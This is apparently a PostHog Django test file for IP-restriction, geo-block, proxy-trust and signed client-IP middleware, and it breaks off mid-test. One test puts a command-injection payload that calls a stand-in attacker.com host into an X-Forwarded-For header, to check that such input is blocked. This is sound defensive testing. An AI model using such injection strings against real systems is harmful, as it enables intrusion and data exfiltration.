import hmac
import json
import hashlib
from collections.abc import Mapping
from datetime import datetime, timedelta
from typing import Any, cast
from urllib.parse import urlencode

import pytest
import time_machine
from posthog.test.base import APIBaseTest, FuzzyInt, override_settings
from unittest.mock import MagicMock, Mock, patch

from django.conf import settings
from django.contrib.auth.models import AnonymousUser
from django.contrib.contenttypes.models import ContentType
from django.contrib.sessions.backends.signed_cookies import SessionStore as SignedCookieSessionStore
from django.core.cache import cache
from django.db import connection, transaction
from django.http import HttpRequest, HttpResponse, HttpResponseRedirect
from django.test import (
    AsyncClient,
    Client as DjangoClient,
    RequestFactory,
    SimpleTestCase,
)
from django.test.utils import CaptureQueriesContext
from django.urls import path, resolve, reverse
from django.utils import timezone

import requests
import structlog
from loginas import settings as la_settings
from parameterized import parameterized
from prometheus_client import REGISTRY
from rest_framework import status
from rest_framework.exceptions import ValidationError
from social_core.backends.base import BaseAuth
from social_core.exceptions import AuthCanceled, AuthFailed, AuthMissingParameter, AuthStateForbidden, AuthStateMissing
from structlog.testing import capture_logs

from posthog.api.current_alias_usage import (
    CURRENT_ALIAS_USED_EVENT,
    FLAT_ROUTE_USED_EVENT,
    REQUEST_SCOPE_SHADOW_METRIC,
    TOKEN_ON_PROJECT_PATH_USED_EVENT,
    CurrentAliasScope,
    current_alias_scope,
)
from posthog.api.test.test_organization import create_organization
from posthog.api.test.test_team import create_team
from posthog.clickhouse.query_tagging import get_query_tags
from posthog.client_build_middleware import ClientBuildSkewMiddleware
from posthog.constants import AvailableFeature
from posthog.helpers.impersonation import IMPERSONATION_BLOCKED_METRIC
from posthog.helpers.sso import IMPERSONATED_SOCIAL_LINK_ERROR
from posthog.ip_restrictions import enforce_ip_restrictions, get_ip_restriction_denial
from posthog.middleware import (
    ActivityLoggingMiddleware,
    Fix204Middleware,
    ManagedProxyClientIPMiddleware,
    MissingStaticFileMiddleware,
    SignedClientIPOutcome,
    UnversionedStaticPathMiddleware,
    per_request_logging_context_middleware,
    request_route,
    user_logging_context_middleware,
)
from posthog.models.activity_logging.activity_log import ActivityLog
from posthog.models.oauth import OAuthAccessToken, OAuthApplication
from posthog.models.organization import Organization, OrganizationMembership
from posthog.models.organization_invite import InviteExpiredException, OrganizationInvite
from posthog.models.organization_ip_restrictions import OrganizationIPRestrictions
from posthog.models.personal_api_key import PersonalAPIKey
from posthog.models.team import Team
from posthog.models.user import User, UserType
from posthog.models.utils import generate_random_token_personal, hash_key_value
from posthog.run_mode import derive_run_mode
from posthog.session.activity import session_public_id
from posthog.settings import SITE_URL, base_variables
from posthog.utils import get_ip_address, get_trusted_client_ip

from products.access_control.backend.models.access_control import AccessControl
from products.access_control.backend.models.role import Role, RoleMembership
from products.actions.backend.facade.testing import create_action
from products.cohorts.backend.models.cohort import Cohort
from products.dashboards.backend.models.dashboard import Dashboard
from products.feature_flags.backend.models.feature_flag import FeatureFlag
from products.product_analytics.backend.facade.models import Insight


def _social_auth_backend() -> BaseAuth:
    return cast(BaseAuth, MagicMock())


MANAGED_PROXY_KEY = "managed-proxy-test-key"
MANAGED_PROXY_OLD_KEY = "managed-proxy-old-key"
MANAGED_PROXY_NOW = 1_800_000_000
MANAGED_PROXY_EDGE_IP = "198.51.100.10"
MANAGED_PROXY_CLIENT_IP = "203.0.113.7"
# GeoIP resolves these two, so the geo-block can tell them apart.
MANAGED_PROXY_GERMAN_CLIENT_IP = "45.90.4.87"
MANAGED_PROXY_NON_GERMAN_EDGE_IP = "28.160.62.192"
# hex(HMAC-SHA256(MANAGED_PROXY_KEY, f"{MANAGED_PROXY_CLIENT_IP}:{MANAGED_PROXY_NOW}")), computed
# independently of _managed_proxy_signature so that it pins the format the Worker also asserts.
MANAGED_PROXY_KNOWN_ANSWER_SIGNATURE = "f825f520f1c3a2ef243b6a055a528b8ce94a3b4b9110bb6f3c2b568191e7b717"
MANAGED_PROXY_KNOWN_ANSWER_HEADERS = {
    "HTTP_X_POSTHOG_CLIENT_IP": MANAGED_PROXY_CLIENT_IP,
    "HTTP_X_POSTHOG_CLIENT_IP_TIMESTAMP": str(MANAGED_PROXY_NOW),
    "HTTP_X_POSTHOG_CLIENT_IP_SIGNATURE": MANAGED_PROXY_KNOWN_ANSWER_SIGNATURE,
}


def _managed_proxy_signature(key: str, ip: str, timestamp: str) -> str:
    return hmac.new(key.encode(), f"{ip}:{timestamp}".encode(), hashlib.sha256).hexdigest()


def _managed_proxy_headers(
    ip: str = MANAGED_PROXY_CLIENT_IP,
    *,
    key: str = MANAGED_PROXY_KEY,
    signed_ip: str | None = None,
    timestamp: int | str = MANAGED_PROXY_NOW,
) -> dict[str, Any]:  # dict[str, str] does not unpack into the test client's typed keyword arguments
    return {
        "HTTP_X_POSTHOG_CLIENT_IP": ip,
        "HTTP_X_POSTHOG_CLIENT_IP_TIMESTAMP": str(timestamp),
        "HTTP_X_POSTHOG_CLIENT_IP_SIGNATURE": _managed_proxy_signature(key, signed_ip or ip, str(timestamp)),
    }


MCP_CLIENT_IP_KEY = "mcp-client-ip-test-key"
MCP_CLIENT_IP_OLD_KEY = "mcp-client-ip-old-key"
MCP_POD_IP = "10.0.0.5"


def _mcp_client_ip_headers(
    ip: str = MANAGED_PROXY_CLIENT_IP,
    *,
    key: str = MCP_CLIENT_IP_KEY,
    timestamp: int | str = MANAGED_PROXY_NOW,
) -> dict[str, Any]:  # dict[str, str] does not unpack into the test client's typed keyword arguments
    return {
        "HTTP_X_POSTHOG_MCP_CLIENT_IP": ip,
        "HTTP_X_POSTHOG_MCP_CLIENT_IP_TIMESTAMP": str(timestamp),
        "HTTP_X_POSTHOG_MCP_CLIENT_IP_SIGNATURE": _managed_proxy_signature(key, ip, str(timestamp)),
    }


class TestIPRestrictionsMiddleware(APIBaseTest):
    @parameterized.expand([("/",), ("/project/{team_id}/feature_flags",)])
    def test_renders_a_recovery_page_for_blocked_browser_navigation(self, path: str) -> None:
        OrganizationIPRestrictions.objects.create(organization=self.organization, ip_restrictions=["203.0.113.0/24"])
        path = path.format(team_id=self.team.id)
        response = self.client.get(path, REMOTE_ADDR="198.51.100.7", HTTP_ACCEPT="text/html")

        self.assertContains(response, "Your IP address is blocked", status_code=403)
        self.assertContains(response, "198.51.100.7", status_code=403)
        self.assertContains(response, f'href="{path}"', status_code=403)
        self.assertContains(response, 'action="/logout"', status_code=403)
        self.assertIn("no-store", response.headers["Cache-Control"])

    @parameterized.expand(
        [
            ("/api/organizations/@current/",),
            ("/api/projects/{team_id}/feature_flags/",),
            ("/api/projects/{team_id}/conversations/tickets/",),
        ]
    )
    def test_blocks_an_ip_outside_the_allowlist(self, path: str) -> None:
        OrganizationIPRestrictions.objects.create(organization=self.organization, ip_restrictions=["203.0.113.0/24"])

        response = self.client.get(
            path.format(team_id=self.team.id), REMOTE_ADDR="198.51.100.7", HTTP_ACCEPT="text/html,application/json"
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        data = response.json()
        self.assertEqual(data["code"], "ip_not_allowed")
        self.assertEqual(data["ip"], "198.51.100.7")
        self.assertIn("198.51.100.7", data["detail"])

    @parameterized.expand(
        [
            (operation, ip, expected)
            for operation in ("get_or_set", "get", "set")
            for ip, expected in (
                ("203.0.113.7", status.HTTP_200_OK),
                ("198.51.100.7", status.HTTP_403_FORBIDDEN),
            )
        ]
    )
    def test_cache_failures_use_authoritative_policies(self, operation: str, ip: str, expected: int) -> None:
        OrganizationIPRestrictions.objects.create(organization=self.organization, ip_restrictions=["203.0.113.0/24"])
        with (
            patch(f"posthog.ip_restrictions.cache.{operation}", side_effect=RuntimeError("cache unavailable")),
            CaptureQueriesContext(connection) as queries,
        ):
            response = self.client.get(f"/api/projects/{self.team.id}/feature_flags/", REMOTE_ADDR=ip)
        self.assertEqual(response.status_code, expected)
        policy_reads = [
            query for query in queries.captured_queries if 'FROM "posthog_organizationiprestrictions"' in query["sql"]
        ]
        self.assertEqual(len(policy_reads), 1)

    def test_impersonated_sessions_are_not_blocked(self):
        OrganizationIPRestrictions.objects.create(organization=self.organization, ip_restrictions=["203.0.113.0/24"])
        session = self.client.session
        session[la_settings.USER_SESSION_FLAG] = "original-user"
        session.save()

        response = self.client.get("/api/organizations/@current/", REMOTE_ADDR="198.51.100.7")

        self.assertEqual(response.status_code, status.HTTP_200_OK)

    @override_settings(ROOT_URLCONF=__name__)
    def test_cached_restrictions_skip_the_database_on_later_requests(self):
        OrganizationIPRestrictions.objects.create(
            organization=self.organization, ip_restrictions=["203.0.113.0/24"], enabled=True
        )
        self.client.get("/api/_http_request_id_probe/", REMOTE_ADDR="203.0.113.42")

        with CaptureQueriesContext(connection) as queries:
            response = self.client.get("/api/_http_request_id_probe/", REMOTE_ADDR="198.51.100.7")

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertFalse(
            any("posthog_organizationiprestrictions" in query["sql"] for query in queries.captured_queries)
        )

    @override_settings(ROOT_URLCONF=__name__)
    def test_saving_restrictions_invalidates_the_cached_rules(self):
        config = OrganizationIPRestrictions.objects.create(
            organization=self.organization, ip_restrictions=["203.0.113.0/24"], enabled=True
        )
        self.client.get("/api/_http_request_id_probe/", REMOTE_ADDR="203.0.113.42")

        config.ip_restrictions = ["10.0.0.0/8"]
        # The signal invalidates the cache on commit, so run the queued callback before the next request.
        with self.captureOnCommitCallbacks(execute=True):
            config.save()

        response = self.client.get("/api/_http_request_id_probe/", REMOTE_ADDR="203.0.113.42")

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)

    def test_policy_change_during_cache_fill_cannot_restore_old_rules(self) -> None:
        config = OrganizationIPRestrictions.objects.create(
            organization=self.organization, ip_restrictions=["203.0.113.0/24"], enabled=False
        )
        original_set = cache.set

        def enable_before_cache_write(key: str, value: object, timeout: int) -> None:
            with self.captureOnCommitCallbacks(execute=True):
                config.enabled = True
                config.save()
            original_set(key, value, timeout)

        with patch("posthog.ip_restrictions.cache.set", side_effect=enable_before_cache_write):
            self.assertIsNone(get_ip_restriction_denial(self.user, "198.51.100.7"))

        self.assertIsNotNone(get_ip_restriction_denial(self.user, "198.51.100.7"))

    def test_enabled_with_no_rules_does_not_block(self):
        OrganizationIPRestrictions.objects.create(
            organization=self.organization,
            ip_restrictions=[],
            enabled=True,
        )

        response = self.client.get("/api/organizations/@current/", REMOTE_ADDR="198.51.100.7")

        self.assertEqual(response.status_code, status.HTTP_200_OK)

    def test_disabled_restrictions_do_not_block(self):
        OrganizationIPRestrictions.objects.create(
            organization=self.organization,
            ip_restrictions=["203.0.113.0/24"],
            enabled=False,
        )

        response = self.client.get("/api/organizations/@current/", REMOTE_ADDR="198.51.100.7")

        self.assertEqual(response.status_code, status.HTTP_200_OK)

    @parameterized.expand([("203.0.113.42",), ("2001:db8::1",)])
    def test_allows_an_ip_inside_the_allowlist(self, ip: str):
        OrganizationIPRestrictions.objects.create(
            organization=self.organization, ip_restrictions=["203.0.113.0/24", "2001:db8::/32"]
        )

        response = self.client.get("/api/organizations/@current/", REMOTE_ADDR=ip)

        self.assertEqual(response.status_code, status.HTTP_200_OK)

    def test_cache_invalidation_failure_does_not_abort_commit_callbacks(self) -> None:
        config = OrganizationIPRestrictions.objects.create(
            organization=self.organization, ip_restrictions=["203.0.113.0/24"]
        )
        later_callback = Mock()
        with (
            patch("posthog.ip_restrictions.cache.delete_many", side_effect=RuntimeError("cache unavailable")),
            patch("posthog.tasks.ip_restrictions.retry_ip_restrictions_invalidation.delay") as retry,
        ):
            with self.captureOnCommitCallbacks(execute=True):
                config.enabled = False
                config.save()
                transaction.on_commit(later_callback)
        later_callback.assert_called_once()
        self.assertTrue(retry.called)
        config.refresh_from_db()
        self.assertFalse(config.enabled)

    @parameterized.expand([(None, False), ("198.51.100.7", False), ("203.0.113.7", True)])
    def test_delegated_credentials_require_an_allowed_ip(self, verified_ip: str | None, allowed: bool) -> None:
        from types import SimpleNamespace

        from rest_framework.exceptions import PermissionDenied

        OrganizationIPRestrictions.objects.create(organization=self.organization, ip_restrictions=["203.0.113.0/24"])
        request = RequestFactory().get("/", REMOTE_ADDR="198.51.100.7")
        if verified_ip:
            setattr(request, "verified_mcp_client_ip", verified_ip)  # noqa: B010 -- middleware adds this attribute dynamically
        authenticator = SimpleNamespace(activity_credential_type="personal_api_key", is_user_delegated=True)
        if allowed:
            enforce_ip_restrictions(request, self.user, authenticator)
        else:
            with self.assertRaises(PermissionDenied):
                enforce_ip_restrictions(request, self.user, authenticator)

    def test_logout_prefix_does_not_exempt_the_frontend(self) -> None:
        OrganizationIPRestrictions.objects.create(organization=self.organization, ip_restrictions=["203.0.113.0/24"])
        response = self.client.get("/logout-extra?deferred_app_context=0", REMOTE_ADDR="198.51.100.7")
        self.assertEqual(response.status_code, 403)
        self.assertEqual(response.json()["code"], "ip_not_allowed")

    @override_settings(IS_BEHIND_PROXY=True, TRUSTED_PROXIES="10.0.0.0/8")
    def test_untrusted_forwarded_ip_cannot_bypass_restrictions(self) -> None:
        OrganizationIPRestrictions.objects.create(organization=self.organization, ip_restrictions=["203.0.113.0/24"])
        response = self.client.get(
            "/api/organizations/@current/", REMOTE_ADDR="198.51.100.7", HTTP_X_FORWARDED_FOR="203.0.113.7"
        )
        self.assertEqual(response.status_code, 403)

    def test_joining_a_restricted_organization_invalidates_cached_rules(self) -> None:
        from posthog.models import Organization, OrganizationMembership

        self.assertIsNone(get_ip_restriction_denial(self.user, "198.51.100.7"))
        organization = Organization.objects.create(name="Restricted example")
        OrganizationIPRestrictions.objects.create(organization=organization, ip_restrictions=["203.0.113.0/24"])
        with self.captureOnCommitCallbacks(execute=True):
            OrganizationMembership.objects.create(organization=organization, user=self.user)
        self.assertIsNone(get_ip_restriction_denial(self.user, "198.51.100.7"))
        self.assertIsNotNone(get_ip_restriction_denial(self.user, "198.51.100.7", str(organization.id)))

    @parameterized.expand(
        [
            (credential, path, expected)
            for credential in ("session", "personal_api_key")
            for path, expected in (
                ("/api/organizations/{restricted_org}/", 403),
                ("/api/organizations/{restricted_org_upper}/", 403),
                ("/api/organizations/{restricted_org}/members/", 403),
                ("/api/projects/{restricted_team}/", 403),
                ("/api/projects/{restricted_team}/feature_flags/", 403),
                ("/api/projects/{other_team}/feature_flags/?token={restricted_token}", 403),
                ("/api/projects/0/feature_flags/?token={restricted_token}", 403),
                ("/api/feature_flag/?token={restricted_token}", 403),
                ("/api/projects/{other_team}/feature_flags/?api_key={restricted_token}", 403),
                ("/api/billing/?organization_id={restricted_org}", 403),
                ("/api/organizations/{other_org}/", 200),
                ("/api/organizations/{other_org}/members/", 200),
                ("/api/projects/{other_team}/", 200),
                ("/api/projects/{other_team}/feature_flags/", 200),
                ("/api/projects/{restricted_team}/feature_flags/?token={other_token}", 200),
            )
        ]
    )
    def test_ip_policy_applies_to_the_requested_organization(self, credential: str, path: str, expected: int) -> None:
        other = Organization.objects.create(name="Other example organization")
        other_team = Team.objects.create(organization=other)
        self.user.join(organization=other)
        OrganizationIPRestrictions.objects.create(organization=self.organization, ip_restrictions=["203.0.113.0/24"])
        self.user.current_organization = other
        self.user.current_team = other_team
        self.user.save()
        if credential == "personal_api_key":
            self.client.logout()
            token = generate_random_token_personal()
            PersonalAPIKey.objects.create(
                user=self.user,
                label="Example key",
                secure_value=hash_key_value(token),
                scopes=[
                    "organization:read",
                    "organization_member:read",
                    "project:read",
                    "feature_flag:read",
                    "billing:read",
                ],
            )
            self.client.credentials(HTTP_AUTHORIZATION=f"Bearer {token}")
        response = self.client.get(
            path.format(
                restricted_org=self.organization.id,
                restricted_org_upper=str(self.organization.id).upper(),
                restricted_team=self.team.id,
                restricted_token=self.team.api_token,
                other_org=other.id,
                other_team=other_team.id,
                other_token=other_team.api_token,
            ),
            REMOTE_ADDR="198.51.100.7",
        )
        self.assertEqual(response.status_code, expected, response.content)

        if expected == status.HTTP_403_FORBIDDEN:
            self.assertEqual(response.json()["code"], "ip_not_allowed")

    @parameterized.expand(
        [
            ("/",),
            ("/_app_context",),
            ("/api/user/prepare_toolbar_preloaded_flags/",),
            ("/api/user/get_toolbar_preloaded_flags/",),
            ("/api/organizations/@current/",),
        ]
    )
    def test_current_team_policy_applies_when_selected_organization_differs(self, path: str) -> None:
        other = Organization.objects.create(name="Open example organization")
        self.user.join(organization=other)
        self.user.current_organization = other
        self.user.current_team = self.team
        self.user.save(update_fields=["current_organization", "current_team"])
        OrganizationIPRestrictions.objects.create(organization=self.organization, ip_restrictions=["203.0.113.0/24"])

        response = self.client.get(path, REMOTE_ADDR="198.51.100.7")

        self.assertEqual(response.status_code, 200 if path.startswith("/api/organizations/") else 403)
        if response.status_code == 403:
            self.assertEqual(response.json()["code"], "ip_not_allowed")

    @parameterized.expand(
        [
            ("get", "/api/users/@me/"),
            ("get", "/api/organizations/"),
            ("patch", "/api/users/@me/"),
            ("delete", "/api/organizations/{organization_id}/members/@me/"),
            ("delete", "/api/organizations/{organization_id}/members/{user_uuid}/"),
        ]
    )
    def test_ip_policy_preserves_account_recovery(self, method: str, path: str) -> None:
        other = Organization.objects.create(name="Other example organization")
        Team.objects.create(organization=other)
        self.user.join(organization=other)
        self.organization_membership.level = OrganizationMembership.Level.MEMBER
        self.organization_membership.save()
        OrganizationIPRestrictions.objects.create(organization=self.organization, ip_restrictions=["203.0.113.0/24"])
        response = getattr(self.client, method)(
            path.format(organization_id=self.organization.id, user_uuid=self.user.uuid),
            {"set_current_organization": str(other.id)} if method == "patch" else {},
            format="json",
            REMOTE_ADDR="198.51.100.7",
        )
        self.assertEqual(response.status_code, 204 if method == "delete" else 200, response.content)
        if method == "patch":
            self.user.refresh_from_db()
            self.assertEqual(self.user.current_organization_id, other.id)
        if method == "delete":
            self.assertFalse(self.user.organization_memberships.filter(organization=self.organization).exists())


class TestAccessMiddleware(APIBaseTest):
    CONFIG_AUTO_LOGIN = False

    def test_ip_range(self):
        """
        Also test that capture endpoint is not restrictied by ALLOWED_IP_BLOCKS
        """

        with self.settings(ALLOWED_IP_BLOCKS=["192.168.0.0/31", "127.0.0.0/25", "128.0.0.1"]):
            # not in list
            response = self.client.get("/", REMOTE_ADDR="10.0.0.1")
            self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
            self.assertIn(b"PostHog is not available", response.content)

            # /31 block
            response = self.client.get("/", REMOTE_ADDR="192.168.0.1")
            self.assertNotEqual(response.status_code, status.HTTP_403_FORBIDDEN)
            self.assertNotIn(b"PostHog is not available", response.content)

            response = self.client.get("/", REMOTE_ADDR="192.168.0.2")
            self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
            self.assertIn(b"PostHog is not available", response.content)

            # /24 block
            response = self.client.get("/", REMOTE_ADDR="127.0.0.1")
            self.assertNotEqual(response.status_code, status.HTTP_403_FORBIDDEN)
            self.assertNotIn(b"PostHog is not available", response.content)

            response = self.client.get("/", REMOTE_ADDR="127.0.0.100")
            self.assertNotEqual(response.status_code, status.HTTP_403_FORBIDDEN)
            self.assertNotIn(b"PostHog is not available", response.content)

            response = self.client.get("/", REMOTE_ADDR="127.0.0.200")
            self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
            self.assertIn(b"PostHog is not available", response.content)

            # precise ip
            response = self.client.get("/", REMOTE_ADDR="128.0.0.1")
            self.assertNotEqual(response.status_code, status.HTTP_403_FORBIDDEN)
            self.assertNotIn(b"PostHog is not available", response.content)

            response = self.client.get("/", REMOTE_ADDR="128.0.0.2")
            self.assertIn(b"PostHog is not available", response.content)

    def test_trusted_proxies(self):
        with self.settings(
            ALLOWED_IP_BLOCKS=["192.168.0.0/31", "127.0.0.0/25,128.0.0.1"],
            USE_X_FORWARDED_HOST=True,
        ):
            with self.settings(TRUSTED_PROXIES="10.0.0.1"):
                response = self.client.get(
                    "/",
                    REMOTE_ADDR="10.0.0.1",
                    headers={"x-forwarded-for": "192.168.0.1,10.0.0.1"},
                )
                self.assertNotIn(b"PostHog is not available", response.content)

    def test_attempt_spoofing(self):
        with self.settings(
            ALLOWED_IP_BLOCKS=["192.168.0.0/31", "127.0.0.0/25,128.0.0.1"],
            USE_X_FORWARDED_HOST=True,
        ):
            with self.settings(TRUSTED_PROXIES="10.0.0.1"):
                response = self.client.get(
                    "/",
                    REMOTE_ADDR="10.0.0.1",
                    headers={"x-forwarded-for": "192.168.0.1,10.0.0.2"},
                )
                self.assertEqual(response.status_code, 403)
                self.assertIn(b"PostHog is not available", response.content)

    def test_trust_all_proxies(self):
        with self.settings(
            ALLOWED_IP_BLOCKS=["192.168.0.0/31", "127.0.0.0/25,128.0.0.1"],
            USE_X_FORWARDED_HOST=True,
        ):
            with self.settings(TRUST_ALL_PROXIES=True):
                response = self.client.get(
                    "/",
                    REMOTE_ADDR="10.0.0.1",
                    headers={"x-forwarded-for": "192.168.0.1,10.0.0.1"},
                )
                self.assertNotIn(b"PostHog is not available", response.content)

    def test_blocked_geoip_regions(self):
        with self.settings(
            BLOCKED_GEOIP_REGIONS=["DE"],
            USE_X_FORWARDED_HOST=True,
        ):
            with self.settings(TRUST_ALL_PROXIES=True):
                response = self.client.get(
                    "/",
                    REMOTE_ADDR="45.90.4.87",
                )
                self.assertIn(b"PostHog is not available", response.content)
                response = self.client.get(
                    "/",
                    REMOTE_ADDR="28.160.62.192",
                )
                self.assertNotIn(b"PostHog is not available", response.content)

        with self.settings(
            BLOCKED_GEOIP_REGIONS=["DE"],
            USE_X_FORWARDED_HOST=True,
        ):
            with self.settings(TRUST_ALL_PROXIES=True):
                response = self.client.get("/", REMOTE_ADDR="28.160.62.192", headers={"x-forwarded-for": ""})
                self.assertNotIn(b"PostHog is not available", response.content)

    def test_ip_with_port_stripped(self):
        """IP addresses with ports should have the port stripped before validation."""
        with self.settings(
            ALLOWED_IP_BLOCKS=["192.168.0.0/24"],
            USE_X_FORWARDED_HOST=True,
            TRUST_ALL_PROXIES=True,
        ):
            # IPv4 with port
            response = self.client.get("/", headers={"x-forwarded-for": "192.168.0.1:8080"})
            self.assertNotIn(b"PostHog is not available", response.content)

            # IPv6 with port (bracketed format)
            response = self.client.get("/", headers={"x-forwarded-for": "[::1]:443"})
            # ::1 is not in allowed blocks, so should be blocked
            self.assertIn(b"PostHog is not available", response.content)

    def test_malformed_ip_blocked(self):
        """Malformed IPs and attack payloads should be blocked (fail closed)."""
        with self.settings(
            ALLOWED_IP_BLOCKS=["0.0.0.0/0"],
            USE_X_FORWARDED_HOST=True,
            TRUST_ALL_PROXIES=True,
        ):
            # Attack payload in XFF header
            response = self.client.get(
                "/",
                headers={"x-forwarded-for": "nslookup${IFS}attacker.com||curl${IFS}attacker.com"},
            )
            self.assertIn(b"PostHog is not available", response.content)

            # Invalid IP format
            response = self.client.get("/", headers={"x-forwarded-for": "not-an-ip"})
            self.assertIn(b"PostHog is not available", response.content)

            # Valid IP should work
            response = self.client.get("/", headers={"x-forwarded-for": "192.168.1.1"})
            self.assertNotIn(b"PostHog is not available", response.content)

    @parameterized.expand([("signed", MANAGED_PROXY_KEY, True), ("unsigned", "some-other-key", False)])
    def test_blocked_geoip_regions_sees_managed_proxy_client_ip(self, _name: str, key: str, blocked: bool) -> None:
        with (
            self.settings(
                BLOCKED_GEOIP_REGIONS=["DE"],
                USE_X_FORWARDED_HOST=True,
                TRUST_ALL_PROXIES=True,
                MANAGED_PROXY_SIGNING_KEYS=[MANAGED_PROXY_KEY],
            ),
            time_machine.travel(MANAGED_PROXY_NOW, tick=False),
        ):
            response = self.client.get(
                "/",
                HTTP_X_FORWARDED_FOR=MANAGED_PROXY_NON_GERMAN_EDGE_IP,
                **_managed_proxy_headers(MANAGED_PROXY_GERMAN_CLIENT_IP, key=key),
            )

        assert (b"PostHog is not available" in response.content) is blocked


@override_settings(
    MANAGED_PROXY_SIGNING_KEYS=[MANAGED_PROXY_KEY, MANAGED_PROXY_OLD_KEY],
    USE_X_FORWARDED_HOST=True,
    TRUST_ALL_PROXIES=True,
)
class TestManagedProxyClientIPMiddleware(SimpleTestCase):
    def _verification_counts(self) -> dict[str, float]:
        return {
            outcome.value: REGISTRY.get_sample_value(
                "posthog_managed_proxy_client_ip_verifications_total", {"outcome": outcome.value}
            )
            or 0.0
            for outcome in SignedClientIPOutcome
        }

    def _run_middleware(self, meta: dict[str, Any], expected_outcome: str | None) -> tuple[str, str | None]:
        counts_before = self._verification_counts()
        request = RequestFactory().get("/", REMOTE_ADDR="10.0.0.5", HTTP_X_FORWARDED_FOR=MANAGED_PROXY_EDGE_IP, **meta)
        # An earlier middleware may read request.headers, which caches a snapshot of META.
        assert request.headers.get("x-forwarded-for") == MANAGED_PROXY_EDGE_IP
        seen: dict[str, Any] = {}

        def get_response(request: HttpRequest) -> HttpResponse:
            seen["ips"] = (get_ip_address(request), get_trusted_client_ip(request))
            seen["leftover"] = [key for key in request.META if key.startswith("HTTP_X_POSTHOG_CLIENT_IP")] + [
                name for name in request.headers if name.lower().startswith("x-posthog-client-ip")
            ]
            return HttpResponse()

        with time_machine.travel(MANAGED_PROXY_NOW, tick=False):
            ManagedProxyClientIPMiddleware(get_response)(request)

        assert seen["leftover"] == []
        expected_counts = dict(counts_before)
        if expected_outcome:
            expected_counts[expected_outcome] += 1
        assert self._verification_counts() == expected_counts
        return seen["ips"]

    @parameterized.expand(
        [
            ("known_answer_vector", MANAGED_PROXY_KNOWN_ANSWER_HEADERS, MANAGED_PROXY_CLIENT_IP),
            (
                "uppercase_hex",
                {
                    **MANAGED_PROXY_KNOWN_ANSWER_HEADERS,
                    "HTTP_X_POSTHOG_CLIENT_IP_SIGNATURE": MANAGED_PROXY_KNOWN_ANSWER_SIGNATURE.upper(),
                },
                MANAGED_PROXY_CLIENT_IP,
            ),
            ("older_key", _managed_proxy_headers(key=MANAGED_PROXY_OLD_KEY), MANAGED_PROXY_CLIENT_IP),
            ("ipv6", _managed_proxy_headers("2001:db8::1"), "2001:db8::1"),
            ("oldest_timestamp", _managed_proxy_headers(timestamp=MANAGED_PROXY_NOW - 60), MANAGED_PROXY_CLIENT_IP),
            ("newest_timestamp", _managed_proxy_headers(timestamp=MANAGED_PROXY_NOW + 5), MANAGED_PROXY_CLIENT_IP),
        ]
    )
    def test_valid_signature_sets_client_ip(self, _name: str, meta: dict[str, Any], expected_ip: str) -> None:
        assert self._run_middleware(meta, "valid") == (expected_ip, expected_ip)

    @parameterized.expand(
        [
            ("no_headers", {}, None),
            ("unknown_key", _managed_proxy_headers(key="some-other-key"), "bad_signature"),
            ("signed_for_another_ip", _managed_proxy_headers(signed_ip="192.0.2.1"), "bad_signature"),
            (
                "expired_timestamp",
                _managed_proxy_headers(timestamp=MANAGED_PROXY_NOW - 61),
                "timestamp_out_of_window",
            ),
            (
                "future_timestamp",
                _managed_proxy_headers(timestamp=MANAGED_PROXY_NOW + 6),
                "timestamp_out_of_window",
            ),
            ("non_numeric_timestamp", _managed_proxy_headers(timestamp="1800000000.0"), "invalid_input"),
            ("oversized_timestamp", _managed_proxy_headers(timestamp="1" * 5000), "invalid_input"),
            ("malformed_ip", _managed_proxy_headers("not-an-ip"), "invalid_input"),
            (
                "missing_timestamp",
                {k: v for k, v in _managed_proxy_headers().items() if k != "HTTP_X_POSTHOG_CLIENT_IP_TIMESTAMP"},
                "invalid_input",
            ),
            (
                "empty_signature",
                {**_managed_proxy_headers(), "HTTP_X_POSTHOG_CLIENT_IP_SIGNATURE": ""},
                "invalid_input",
            ),
            (
                "non_ascii_signature",
                {**_managed_proxy_headers(), "HTTP_X_POSTHOG_CLIENT_IP_SIGNATURE": "é" * 64},
                "bad_signature",
            ),
        ]
    )
    def test_unverified_request_keeps_edge_ip(
        self, _name: str, meta: dict[str, Any], expected_outcome: str | None
    ) -> None:
        assert self._run_middleware(meta, expected_outcome) == (MANAGED_PROXY_EDGE_IP, MANAGED_PROXY_EDGE_IP)

    @parameterized.expand(
        [
            ("no_keys", [], "not_configured"),
            ("empty_key", [""], "not_configured"),
            ("empty_key_in_list", [MANAGED_PROXY_KEY, ""], "bad_signature"),
        ]
    )
    def test_signing_key_list_keeps_edge_ip(self, _name: str, keys: list[str], expected_outcome: str) -> None:
        with self.settings(MANAGED_PROXY_SIGNING_KEYS=keys):
            client_ips = self._run_middleware(_managed_proxy_headers(key="some-other-key"), expected_outcome)

        assert client_ips == (MANAGED_PROXY_EDGE_IP, MANAGED_PROXY_EDGE_IP)

    def test_runs_before_the_middleware_that_logs_the_forwarded_for_header(self) -> None:
        # per_request_logging_context_middleware reads x-forwarded-for on the request path, so it
        # only records the signed IP while it stays below this middleware. AllowIPMiddleware and axes
        # read the client IP at or after the view, so their position does not constrain this one.
        middleware = list(settings.MIDDLEWARE)
        assert middleware.index("posthog.middleware.ManagedProxyClientIPMiddleware") < middleware.index(
            "posthog.middleware.per_request_logging_context_middleware"
        )


@patch("posthog.client_build_middleware.get_git_commit_short", return_value="abc1234567")
class TestClientBuildSkewMiddleware(SimpleTestCase):
    def _skew_counts(self) -> dict[tuple[str, str], float]:
        return {
            (builds, status_class): REGISTRY.get_sample_value(
                "posthog_api_requests_by_client_build_total", {"builds": builds, "status_class": status_class}
            )
            or 0.0
            for builds in ("same", "different")
            for status_class in ("2xx", "5xx")
        }

    @parameterized.expand(
        [
            ("same_build", "abc1234567", 200, ("same", "2xx")),
            ("different_build", "0123456789", 500, ("different", "5xx")),
            ("no_client_build", None, 200, None),
            ("not_hex", "abc123456z", 200, None),
            ("too_long", "a" * 41, 200, None),
        ]
    )
    def test_counts_api_requests_by_client_build(
        self,
        _mock_commit: MagicMock,
        _name: str,
        client_build: str | None,
        status_code: int,
        expected_labels: tuple[str, str] | None,
    ) -> None:
        headers = {"X-PostHog-Client-Build": client_build} if client_build else None
        request = RequestFactory().get("/api/projects/2/insights/", headers=headers)
        counts_before = self._skew_counts()

